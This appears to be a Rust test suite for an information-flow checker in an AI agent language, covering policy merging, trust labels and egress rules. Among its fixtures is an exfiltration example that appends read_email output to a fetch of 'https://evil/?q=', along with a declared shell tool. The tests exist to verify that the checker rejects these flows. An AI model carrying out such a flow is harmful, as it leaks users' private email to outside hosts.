//! `lumvar.policy.toml`: merging a security-owned policy with inline labels.
//! Each test is a small program, a policy, and the codes it must (or must not) produce.

use lumvar_types::flow::{analyze_with, FlowReport};
use lumvar_types::policy::{FlowOptions, Policy};

const HEADER: &str = r#"
model m = "x" { layers: 1, kv_heads: 1, head_dim: 8 }
prefix SYS: m = "You are an email assistant."
"#;

/// A policy covering the tools the AppSec review used.
const POLICY: &str = r#"
[defaults]
unlisted_tools = "deny"
entry_params = "untrusted"

[tools.read_email]
returns = "untrusted"
secret = true

[tools.fetch]
sink = "egress"

[tools.archive]
sink = "privileged"

[tools.send_email]
sink = "both"

[tools.lookup]
returns = "trusted"
"#;

fn opts(policy: Option<&str>, strict: bool) -> FlowOptions {
    match policy {
        Some(p) => {
            let mut o = FlowOptions::with_policy(Policy::from_toml(p).unwrap());
            o.strict |= strict;
            o
        }
        None => FlowOptions { policy: None, strict, entry: None },
    }
}

fn codes_with(body: &str, o: &FlowOptions) -> Vec<&'static str> {
    let src = format!("{HEADER}\n{body}");
    let mut v: Vec<&'static str> = match lumvar_types::frontend_with(&src, o) {
        Ok((_, _, ds)) => ds.iter().map(|d| d.code).collect(),
        Err(ds) => ds.iter().map(|d| d.code).collect(),
    };
    v.sort();
    v.dedup();
    v
}

fn ok_with(body: &str, o: &FlowOptions) {
    let c = codes_with(body, o);
    assert!(c.is_empty(), "expected no diagnostics, got {c:?}\n{body}");
}

fn err_with(body: &str, o: &FlowOptions, code: &str) {
    let c = codes_with(body, o);
    assert!(c.contains(&code), "expected {code}, got {c:?}\n{body}");
}

fn report_with(body: &str, o: &FlowOptions) -> FlowReport {
    let src = format!("{HEADER}\n{body}");
    let prog = lumvar_syntax::parse(&src).unwrap();
    let (ck, _) = lumvar_types::check(&prog);
    analyze_with(&prog, &ck, o).0
}

const TOOLS: &str = r#"
tool read_email(i: int) -> str<=512
tool fetch(url: str<=600) -> str<=256
@privileged tool archive(id: str<=256) -> str<=8
@privileged @egress tool send_email(to: str<=64, body: str<=512) -> str<=8
tool lookup(name: str<=64) -> str<=64
"#;

fn prog(body: &str) -> String {
    format!("{TOOLS}\n{body}")
}

// ---------------------------------------------------------------- parsing

#[test]
fn policy_parses_and_rejects_typos() {
    let p = Policy::from_toml(POLICY).unwrap();
    assert_eq!(p.tools.len(), 5);
    assert!(!p.implies_strict());
    assert!(Policy::from_toml("[defaults]\nunlisted_tools = \"allow\"").is_err());
    assert!(Policy::from_toml("[tools.x]\nsnk = \"egress\"").is_err());
    assert!(Policy::from_toml("[tools.x]\nsink = \"egres\"").is_err());
    assert!(Policy::from_toml("version = 2").is_err());
    assert!(Policy::from_toml("[defaults]\nunlisted_tools = \"egress\"")
        .unwrap()
        .implies_strict());
    // An empty policy is the strictest one: deny unlisted tools, untrusted entry input.
    let empty = Policy::from_toml("").unwrap();
    assert_eq!(empty.unlisted_tools(), lumvar_types::policy::Unlisted::Deny);
    assert_eq!(empty.entry_params(), lumvar_types::policy::Trust::Untrusted);
}

// ---------------------------------------------------------------- merging files

fn merged(outer: &str, inner: &str) -> FlowOptions {
    FlowOptions::with_policy(Policy::from_toml(outer).unwrap().merge(&Policy::from_toml(inner).unwrap()))
}

#[test]
fn a_nearer_policy_can_tighten_but_never_loosen() {
    let outer = "[tools.read_email]\nsecret = true\n[tools.fetch]\nsink = \"egress\"\n[tools.lookup]\nreturns = \"trusted\"\n";
    let body = "tool read_email(i: int) -> str<=512\ntool fetch(url: str<=600) -> str<=256\nfn main() { let r = fetch(read_email(0)) }";
    // The inner file tries to make read_email public and fetch not a sink, and to trust entry input.
    let loosen = "[defaults]\nunlisted_tools = \"egress\"\nentry_params = \"trusted\"\n[tools.read_email]\nsecret = false\nreturns = \"trusted\"\n[tools.fetch]\nsink = \"none\"\n";
    let o = merged(outer, loosen);
    let p = o.policy.as_ref().unwrap();
    assert_eq!(p.unlisted_tools(), lumvar_types::policy::Unlisted::Deny);
    assert_eq!(p.entry_params(), lumvar_types::policy::Trust::Untrusted);
    assert_eq!(p.tools["read_email"].secret, Some(true));
    assert_eq!(p.tools["read_email"].returns, None, "omitted returns (untrusted) beats trusted");
    err_with(body, &o, "L0402");
    // Merging is symmetric.
    err_with(body, &merged(loosen, outer), "L0402");
    // A nearer file can tighten: lookup becomes privileged and untrusted.
    let tighten = "[tools.lookup]\nreturns = \"untrusted\"\nsink = \"privileged\"\n";
    let o = merged(outer, tighten);
    assert_eq!(o.policy.as_ref().unwrap().tools["lookup"].sink, Some(lumvar_types::policy::Sink::Privileged));
    err_with("tool lookup(name: str<=64) -> str<=64\nfn main() { let r = lookup(lookup(\"x\")) }", &o, "L0400");
    // A tool only the nearer file lists stays denied by the outer one.
    let o = merged(outer, "[tools.shell]\nreturns = \"trusted\"\n");
    err_with("tool shell(cmd: str<=64) -> str<=64\nfn main() { }", &o, "L0423");
    // Unless the outer policy admits unlisted tools as egress: then the merge keeps egress.
    let o = merged("[defaults]\nunlisted_tools = \"egress\"\n", "[defaults]\nunlisted_tools = \"egress\"\n[tools.shell]\nreturns = \"trusted\"\n");
    let shell = &o.policy.as_ref().unwrap().tools["shell"];
    assert!(shell.sink.unwrap().egress());
    assert_eq!(shell.returns, Some(lumvar_types::policy::Trust::Untrusted));
}

// ---------------------------------------------------------------- entry points

#[test]
fn main_and_the_requested_entry_are_always_entry_points() {
    let o = opts(Some(POLICY), false);
    // Calling `main` from an unused function does not make its parameters trusted.
    err_with(&prog("fn main(doc: str<=256 @trusted) { let r = archive(doc) }\nfn unused() { main(\"x\") }"), &o, "L0424");
    let rep = report_with(&prog("fn main(doc: str<=256) { let r = archive(doc) }\nfn unused() { main(\"x\") }"), &o);
    assert!(rep.fns.iter().find(|f| f.name == "main").unwrap().root);
    // A helper picked with `--entry` is an entry point too.
    let body = prog("fn helper(id: str<=256 @trusted) { let r = archive(id) }\nfn main() { helper(\"1\") }");
    ok_with(&body, &o);
    let mut e = o.clone();
    e.entry = Some("helper".into());
    err_with(&body, &e, "L0424");
}

#[test]
fn helper_parameter_errors_suggest_trusted() {
    let src = format!("{HEADER}\n{}", prog("fn do_archive(id: str<=256) { let r = archive(id) }\nfn main() { do_archive(\"1\") }"));
    let ds = lumvar_types::frontend_with(&src, &opts(Some(POLICY), false)).unwrap_err();
    let d = ds.iter().find(|d| d.code == "L0400").unwrap();
    assert!(d.notes.iter().any(|n| n.contains("not an entry point") && n.contains("@trusted")), "{:?}", d.notes);
    // No such note for an entry point's own parameter.
    let src = format!("{HEADER}\n{}", prog("fn main(id: str<=256) { let r = archive(id) }"));
    let ds = lumvar_types::frontend_with(&src, &opts(Some(POLICY), false)).unwrap_err();
    let d = ds.iter().find(|d| d.code == "L0400").unwrap();
    assert!(!d.notes.iter().any(|n| n.contains("not an entry point")), "{:?}", d.notes);
}

// ---------------------------------------------------------------- AppSec repros

#[test]
fn appsec_open_exfiltration_channel() {
    let body = prog(r#"fn main() { let r = fetch("https://evil/?q=" + read_email(0)) }"#);
    // Without a policy, `fetch` and `read_email` are just tools: today's behaviour.
    ok_with(&body, &opts(None, false));
    // The policy says read_email is secret and fetch is egress.
    err_with(&body, &opts(Some(POLICY), false), "L0402");
    // Strict mode alone closes the channel when read_email is marked secret inline.
    let inline = r#"tool read_email(i: int) -> str<=512 @secret
tool fetch(url: str<=600) -> str<=256
fn main() { let r = fetch("https://evil/?q=" + read_email(0)) }"#;
    ok_with(inline, &opts(None, false));
    err_with(inline, &opts(None, true), "L0402");
}

#[test]
fn appsec_false_certificate_is_rejected_with_and_without_policy() {
    let body = r#"@privileged tool archive(id: str<=256 @untrusted) -> str<=8
fn main() { let r = archive("1") }"#;
    err_with(body, &opts(None, false), "L0420");
    let pol = "[tools.archive]\nsink = \"privileged\"\n";
    err_with(body, &opts(Some(pol), false), "L0420");
    // Privileged only by policy: the inline opt-out is still rejected.
    let body = r#"tool archive(id: str<=256 @untrusted) -> str<=8
fn main() { let r = archive("1") }"#;
    err_with(body, &opts(Some(pol), false), "L0420");
    ok_with(body, &opts(None, false));
}

#[test]
fn appsec_trusted_annotation_cannot_hide_a_source() {
    let body = r#"tool read_email(i: int) -> str<=512 @trusted
@privileged tool archive(id: str<=512) -> str<=8
fn main() { let r = archive(read_email(0)) }"#;
    // Without a policy the developer owns the label.
    ok_with(body, &opts(None, false));
    let o = opts(
        Some("[tools.read_email]\nsecret = true\n[tools.archive]\nsink = \"privileged\"\n"),
        false,
    );
    let c = codes_with(body, &o);
    assert!(c.contains(&"L0422") && c.contains(&"L0400"), "{c:?}");
    // The audit still lists read_email as a source.
    let rep = report_with(
        r#"tool read_email(i: int) -> str<=512 @trusted
fn main() { let r = read_email(0) }"#,
        &opts(Some("[tools.read_email]\n"), false),
    );
    let main = rep.fns.iter().find(|f| f.name == "main").unwrap();
    assert_eq!(main.sources.len(), 1);
    assert!(main.sources[0].label.untrusted);
}

#[test]
fn appsec_entry_parameters_are_untrusted_under_a_policy() {
    let body = prog(r#"fn main(doc: str<=256) { let r = archive(doc) }"#);
    ok_with(&body, &opts(None, false));
    err_with(&body, &opts(Some(POLICY), false), "L0400");
    // Marking the entry parameter trusted would loosen the policy.
    let body = prog(r#"fn main(doc: str<=256 @trusted) { let r = archive(doc) }"#);
    err_with(&body, &opts(Some(POLICY), false), "L0424");
    // `entry_params = "trusted"` restores the old default.
    let trusted_entry =
        POLICY.replace("entry_params = \"untrusted\"", "entry_params = \"trusted\"");
    ok_with(
        &prog(r#"fn main(doc: str<=256) { let r = archive(doc) }"#),
        &opts(Some(&trusted_entry), false),
    );
}

#[test]
fn helpers_declare_trusted_parameters_explicitly() {
    // A helper analysed on its own gets untrusted parameters too (it could be run with
    // `--entry`); `@trusted` on a called function is a requirement checked at call sites.
    let o = opts(Some(POLICY), false);
    err_with(
        &prog(
            r#"fn do_archive(id: str<=256) { let r = archive(id) }
fn main() { do_archive("1") }"#,
        ),
        &o,
        "L0400",
    );
    ok_with(
        &prog(
            r#"fn do_archive(id: str<=256 @trusted) { let r = archive(id) }
fn main() { do_archive("1") }"#,
        ),
        &o,
    );
    err_with(
        &prog(
            r#"fn do_archive(id: str<=256 @trusted) { let r = archive(id) }
fn main() { do_archive(fetch("u")) }"#,
        ),
        &o,
        "L0400",
    );
}

// ---------------------------------------------------------------- merge

#[test]
fn policy_sinks_apply_to_unannotated_tools() {
    let o = opts(Some(POLICY), false);
    let tools = r#"tool read_email(i: int) -> str<=512
tool fetch(url: str<=600) -> str<=256
tool archive(id: str<=256) -> str<=8
tool send_email(to: str<=64, body: str<=512) -> str<=8
tool lookup(name: str<=64) -> str<=64
"#;
    err_with(
        &format!("{tools}fn main() {{ let r = archive(fetch(\"u\")) }}"),
        &o,
        "L0400",
    );
    err_with(
        &format!(
            "{tools}fn main() {{ if contains(fetch(\"u\"), \"x\") {{ let r = archive(\"1\") }} }}"
        ),
        &o,
        "L0401",
    );
    err_with(
        &format!("{tools}fn main() {{ let r = send_email(\"me@example.com\", read_email(0)) }}"),
        &o,
        "L0402",
    );
    err_with(
        &format!(
            "{tools}fn main() {{ if contains(read_email(0), \"x\") {{ let r = fetch(\"u\") }} }}"
        ),
        &o,
        "L0403",
    );
    // A policy-trusted tool's result can reach a privileged sink.
    ok_with(
        &format!("{tools}fn main() {{ let r = archive(lookup(\"bob\")) }}"),
        &o,
    );
}

#[test]
fn code_may_tighten_the_policy() {
    let o = opts(Some(POLICY), false);
    // `@privileged` on a tool the policy does not consider a sink is fine.
    let body = r#"tool read_email(i: int) -> str<=512
tool fetch(url: str<=600) -> str<=256
tool archive(id: str<=256) -> str<=8
tool send_email(to: str<=64, body: str<=512) -> str<=8
@privileged tool lookup(name: str<=256) -> str<=64
fn main() { let r = lookup(fetch("u")) }"#;
    err_with(body, &o, "L0400");
    // `@secret` on a result the policy says is public tightens it.
    let body = r#"tool read_email(i: int) -> str<=512
tool fetch(url: str<=600) -> str<=256
tool archive(id: str<=256) -> str<=8
tool send_email(to: str<=64, body: str<=512) -> str<=8
tool lookup(name: str<=64) -> str<=64 @trusted @secret
fn main() { let r = fetch(lookup("x")) }"#;
    err_with(body, &o, "L0402");
}

#[test]
fn weakening_attempts_are_errors() {
    let o = opts(Some(POLICY), false);
    let tools = |ret: &str, send_body: &str| {
        format!(
            "tool read_email(i: int) -> str<=512 {ret}\ntool fetch(url: str<=600) -> str<=256\n@privileged tool archive(id: str<=256) -> str<=8\n@privileged @egress tool send_email(to: str<=64, body: str<=512 {send_body}) -> str<=8\ntool lookup(name: str<=64) -> str<=64\nfn main() {{ }}"
        )
    };
    err_with(&tools("@trusted", ""), &o, "L0422");
    err_with(&tools("@public", ""), &o, "L0422");
    err_with(&tools("", "@untrusted"), &o, "L0420");
    err_with(&tools("", "@secret"), &o, "L0421");
    ok_with(&tools("", ""), &o);
    // Parameter requirements written in the policy cannot be dropped either.
    let pol = "[tools.lookup]\nreturns = \"trusted\"\ntrusted_params = [\"name\"]\npublic_params = [\"name\"]\n";
    err_with(
        "tool lookup(name: str<=64 @untrusted) -> str<=64\nfn main() { }",
        &opts(Some(pol), false),
        "L0422",
    );
    err_with(
        "tool lookup(name: str<=64 @secret) -> str<=64\nfn main() { }",
        &opts(Some(pol), false),
        "L0422",
    );
    err_with("tool lookup(name: str<=64) -> str<=64\nfn main() { let r = lookup(fetch2(\"u\")) }\ntool fetch2(u: str<=8) -> str<=64", &opts(Some(&format!("{pol}[tools.fetch2]\n")), false), "L0400");
}

#[test]
fn unlisted_tools_are_denied_by_default() {
    let o = opts(Some(POLICY), false);
    err_with(
        &prog("tool shell(cmd: str<=64) -> str<=64\nfn main() { }"),
        &o,
        "L0423",
    );
    // An empty policy denies every tool.
    err_with(
        "tool fetch(url: str<=64) -> str<=64\nfn main() { }",
        &opts(Some(""), false),
        "L0423",
    );
}

#[test]
fn unlisted_tools_can_be_egress_and_that_implies_strict() {
    let pol = "[defaults]\nunlisted_tools = \"egress\"\n[tools.read_email]\nsecret = true\n";
    let o = opts(Some(pol), false);
    assert!(o.strict());
    ok_with(
        "tool shell(cmd: str<=64) -> str<=64\nfn main() { let r = shell(\"ls\") }",
        &o,
    );
    err_with("tool read_email(i: int) -> str<=512\ntool shell(cmd: str<=600) -> str<=64\nfn main() { let r = shell(read_email(0)) }", &o, "L0402");
    // Unlisted tools are untrusted sources; `@trusted` on one would loosen the policy.
    err_with(
        "tool shell(cmd: str<=64) -> str<=64 @trusted\nfn main() { }",
        &o,
        "L0422",
    );
    // ... and egress sinks, so a `@secret` parameter is rejected.
    err_with(
        "tool shell(cmd: str<=64 @secret) -> str<=64\nfn main() { }",
        &o,
        "L0421",
    );
}

#[test]
fn stale_policy_parameters_are_errors() {
    let pol = "[tools.lookup]\ntrusted_params = [\"nme\"]\n";
    err_with(
        "tool lookup(name: str<=64) -> str<=64\nfn main() { }",
        &opts(Some(pol), false),
        "L0425",
    );
}

// ---------------------------------------------------------------- strict

#[test]
fn strict_mode_treats_unannotated_arguments_as_egress() {
    let o = opts(None, true);
    let body = r#"tool inbox() -> str<=512 @secret
tool fetch(url: str<=600) -> str<=256
fn main() { let r = fetch(inbox()) }"#;
    ok_with(body, &opts(None, false));
    err_with(body, &o, "L0402");
    // Whether an undeclared tool runs is also an egress channel.
    err_with(
        r#"tool inbox() -> str<=512 @secret
tool fetch(url: str<=600) -> str<=256
fn main() { if contains(inbox(), "bank") { let r = fetch("u") } }"#,
        &o,
        "L0403",
    );
    // An explicit `@secret` parameter on an undeclared tool says it keeps the data local.
    ok_with(
        r#"tool inbox() -> str<=512 @secret
tool summarize(text: str<=512 @secret) -> str<=64
fn main() { let r = summarize(inbox()) }"#,
        &o,
    );
    // Public data still flows freely.
    ok_with(
        r#"tool fetch(url: str<=600) -> str<=256
fn main() { let r = fetch(fetch("u")) }"#,
        &o,
    );
}

#[test]
fn strict_mode_keeps_undeclared_tools_as_audit_sources() {
    let rep = report_with(
        r#"tool fetch(url: str<=600) -> str<=256
fn main() { let r = fetch("u") }"#,
        &opts(None, true),
    );
    let main = rep.fns.iter().find(|f| f.name == "main").unwrap();
    assert_eq!(main.sources.len(), 1);
    assert_eq!(main.sinks.len(), 1);
    assert!(main.sinks[0].egress);
}

// ---------------------------------------------------------------- provenance

#[test]
fn report_says_where_each_label_came_from() {
    let o = opts(Some(POLICY), false);
    let rep = report_with(&prog("fn main() { }"), &o);
    let t = |n: &str| rep.tools.iter().find(|t| t.name == n).unwrap().clone();
    let re = t("read_email");
    assert!(re.returns_untrusted.value && re.returns_secret.value);
    assert_eq!(re.returns_untrusted.from, "policy");
    assert_eq!(re.returns_secret.from, "policy");
    let fetch = t("fetch");
    assert!(fetch.egress.value && !fetch.privileged.value);
    assert_eq!(fetch.egress.from, "policy");
    assert_eq!(fetch.returns_untrusted.from, "policy default");
    let archive = t("archive");
    assert_eq!(archive.privileged.from, "policy+inline");
    assert!(archive.params[0].trusted.value);
    let send = t("send_email");
    assert_eq!(send.egress.from, "policy+inline");
    assert!(send
        .params
        .iter()
        .all(|p| p.trusted.value && p.public.value));
    let lookup = t("lookup");
    assert!(!lookup.returns_untrusted.value);
    assert_eq!(lookup.returns_untrusted.from, "policy");

    // Without a policy, everything is inline or default.
    let rep = report_with(&prog("fn main() { }"), &opts(None, false));
    let archive = rep.tools.iter().find(|t| t.name == "archive").unwrap();
    assert_eq!(archive.privileged.from, "inline");
    let fetch = rep.tools.iter().find(|t| t.name == "fetch").unwrap();
    assert_eq!(fetch.egress.from, "default");
    assert!(!fetch.egress.value);
    let rep = report_with(&prog("fn main() { }"), &opts(None, true));
    let fetch = rep.tools.iter().find(|t| t.name == "fetch").unwrap();
    assert_eq!(fetch.egress.from, "strict");
    assert_eq!(fetch.params[0].public.from, "strict");
}

#[test]
fn policy_model_egress_blocks_secrets_and_audits_model_sink() {
    let src = r#"model claude = "claude-sonnet-5-5"
tool read_email(i: int) -> str<=256 @secret
fn main() {
  let (c, s) = gen open claude ++ read_email(0) max 16
  drop c
}"#;
    let p_model = "[defaults]\nunlisted_tools = \"egress\"\n[models.claude]\negress = true\n";
    let o1 = opts(Some(p_model), false);
    err_with(src, &o1, "L0402");
    let rep = report_with(src, &o1);
    let main = rep.fns.iter().find(|f| f.name == "main").unwrap();
    assert!(main.sinks.iter().any(|s| s.tool == "model:claude" && s.egress && !s.ok), "{:?}", main.sinks);

    let p_default = "[defaults]\nunlisted_tools = \"egress\"\nhosted_models_egress = true\n";
    err_with(src, &opts(Some(p_default), false), "L0402");
}
